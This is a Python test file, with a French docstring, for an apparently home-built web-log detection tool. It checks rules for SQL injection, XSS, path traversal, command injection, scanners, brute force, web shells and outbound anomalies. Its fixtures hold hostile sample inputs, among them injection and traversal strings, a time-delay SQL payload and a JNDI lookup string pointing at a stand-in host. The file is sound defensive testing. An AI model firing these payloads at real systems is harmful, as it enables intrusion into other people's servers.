"""Tests des règles de détection : signatures, comportements, corrélation et exceptions."""
import pytest
from conftest import day, line

from watchtower import pipeline, storage

D = day()
IP = "198.51.100.1"


@pytest.mark.parametrize("rule, kw", [
    ("web_sqli", {"query": "id=1%27%20OR%20%271%27=%271"}),
    ("web_sqli", {"query": "id=1%2527%2520UNION%2520SELECT%25201"}),
    ("web_xss", {"query": "q=%3Cscript%3Ealert(1)%3C/script%3E"}),
    ("web_traversal", {"path": "/a", "query": "f=..%2f..%2fetc/passwd"}),
    ("web_command", {"query": "h=1;cat+/x"}),
    ("web_command", {"ua": "${jndi:ldap://x.test/a}"}),
    ("scan_tool", {"ua": "sqlmap/1.8"}),
    ("scan_sensitive", {"path": "/.env", "status": 404}),
    ("scan_method", {"method": "TRACE", "status": 405}),
])
def test_signature_positive(env, rule, kw):
    assert (rule, IP) in env.run([line(D, **kw)])


def test_benign_traffic_has_no_alert(env):
    assert env.run([
        line(D, 1, query="q=union+europeenne+selection&id=2"),
        line(D, 2, query="a=1;id=2&sort=name+or+date"),
        line(D, 3, query="returnUrl=../accueil&nom=O%27Brien"),
        line(D, 4, path="/environment/webconfig-guide", query="msg=script+de+theatre"),
        line(D, 5, method="POST", path="/login.aspx", status=302),
        line(D, 6, path="/vieux-lien", status=404),
    ]) == {}


def test_sql_delay(env):
    q = "id=1;WAITFOR+DELAY+%270:0:5%27--"
    alerts = env.run([line(D, 1, query=q, taken=5100), line(D, 2, query=q, taken=80, ip="198.51.100.2")])
    assert alerts[("web_sqli_delay", IP)]["severity"] == 4
    assert ("web_sqli_delay", "198.51.100.2") not in alerts


def test_scan_404(env):
    alerts = env.run([line(D, i, path=f"/x{i}", status=404) for i in range(25)]
                     + [line(D, i, path="/meme-lien", status=404, ip="198.51.100.2") for i in range(200)])
    assert ("scan_404", IP) in alerts and ("scan_404", "198.51.100.2") not in alerts


def test_slow_scan_404(env):
    assert ("scan_404", IP) in env.run([line(D, i * 300, path=f"/x{i}", status=404, start="00:00:00") for i in range(110)])


def fail(i, **kw):
    return line(D, i, **{"path": "/app", "status": 401, "sub": 1, "win32": 1326, **kw})


def test_http_brute_force_and_success(env):
    alerts = env.run([fail(i, user="alice") for i in range(12)] + [line(D, 20, path="/app", user="alice")])
    assert ("brute_http", IP) in alerts and alerts[("brute_http_success", IP)]["severity"] == 4


def test_other_user_success_is_not_a_compromise(env):
    alerts = env.run([fail(i, user="alice") for i in range(12)] + [line(D, 20, path="/app", user="bob")])
    assert ("brute_http_success", IP) not in alerts


def test_ntlm_negotiation_is_benign(env):
    lines = []
    for i in range(0, 200, 2):
        lines += [line(D, i, path="/app", status=401, sub=2, win32=5),
                  line(D, i, path="/app", status=401, sub=1, win32=2148074254),
                  line(D, i + 1, path="/app", user="alice")]
    assert env.run(lines) == {}


def test_spray_and_distributed(env):
    alerts = env.run([fail(i, user=f"u{i}") for i in range(6)]
                     + [fail(i, user="admin", ip=f"203.0.113.{i}") for i in range(6)])
    assert ("brute_spray", IP) in alerts and ("brute_distributed", "admin") in alerts
    assert ("brute_distributed", "u1") not in alerts


def test_form_login(env):
    post = {"method": "POST", "path": "/login.aspx"}
    alerts = env.run([line(D, i, **post) for i in range(25)] + [line(D, 30, status=302, **post)]
                     + [line(D, i, ip="198.51.100.2", **post) for i in range(3)]
                     + [line(D, 9, ip="198.51.100.2", status=302, **post)])
    assert {("brute_login", IP), ("brute_login_success", IP)} == set(alerts)


def test_new_script_learning_then_medium(env):
    for ago in range(9, 1, -1):
        env.write(day(ago), [line(day(ago), path="/default.aspx")]
                  + ([line(day(ago), path="/early.aspx")] if ago == 8 else []))
    alerts = env.run([line(D, path="/default.aspx"), line(D, path="/New.aspx/x"), line(D, path="/absent.aspx", status=404)])
    assert alerts[("shell_new_script", "/early.aspx")]["severity"] == 1
    assert alerts[("shell_new_script", "/new.aspx")]["severity"] == 2
    assert len(alerts) == 2


def test_upload_dir_and_rare_script(env):
    alerts = env.run([line(D, i, method="POST", path="/uploads/a.aspx", ref="-") for i in range(6)]
                     + [line(D, path="/uploads/photo.jpg")])
    assert alerts[("shell_upload_dir", "/uploads/a.aspx")]["severity"] == 3
    assert ("shell_rare_script", "/uploads/a.aspx") in alerts and len(alerts) == 2


def test_outbound(env):
    alerts = env.run([line(D, i, ip=f"203.0.{i // 250}.{i % 250}") for i in range(500)]
                     + [line(D, i, size=100_000_000) for i in range(12)])
    assert set(alerts) == {("anomaly_outbound", IP)}


def test_night(env):
    for ago in range(9, 1, -1):
        env.write(day(ago), [line(day(ago), user="alice"), line(day(ago), user="bob", start="01:30:00")])
    alerts = env.run([line(D, i, user=u, start="01:00:00") for u in ("alice", "bob") for i in range(60)])
    assert set(alerts) == {("anomaly_night", "alice")}


def test_correlation(env):
    a = env.run([line(D, query="q=1+union+select+1", status=404), line(D, path="/.env", status=404)])
    assert a[("web_sqli", IP)]["severity"] == 3


def test_exceptions(env):
    with storage.db(env.cfg) as con:
        storage.add_exception(con, "web_sqli", "198.51.*", "", "scanner interne", None)
        storage.add_exception(con, "web_xss", IP, "", "expirée", "2020-01-01")
        with pytest.raises(ValueError):
            storage.add_exception(con, "", "", "", "motif", None)
    alerts = env.run([line(D, query="q=1+union+select+1"), line(D, query="q=<script>"),
                      line(D, query="q=1+union+select+1", ip="203.0.113.1")])
    assert set(alerts) == {("web_xss", IP), ("web_sqli", "203.0.113.1")}


def test_reprocess_drops_obsolete_alert(env):
    env.run([line(D, query="q=1+union+select+1")])
    with storage.db(env.cfg) as con:
        storage.add_exception(con, "web_sqli", IP, "", "test", None)
    assert pipeline.run(env.cfg, D)
    assert env.alerts() == {}
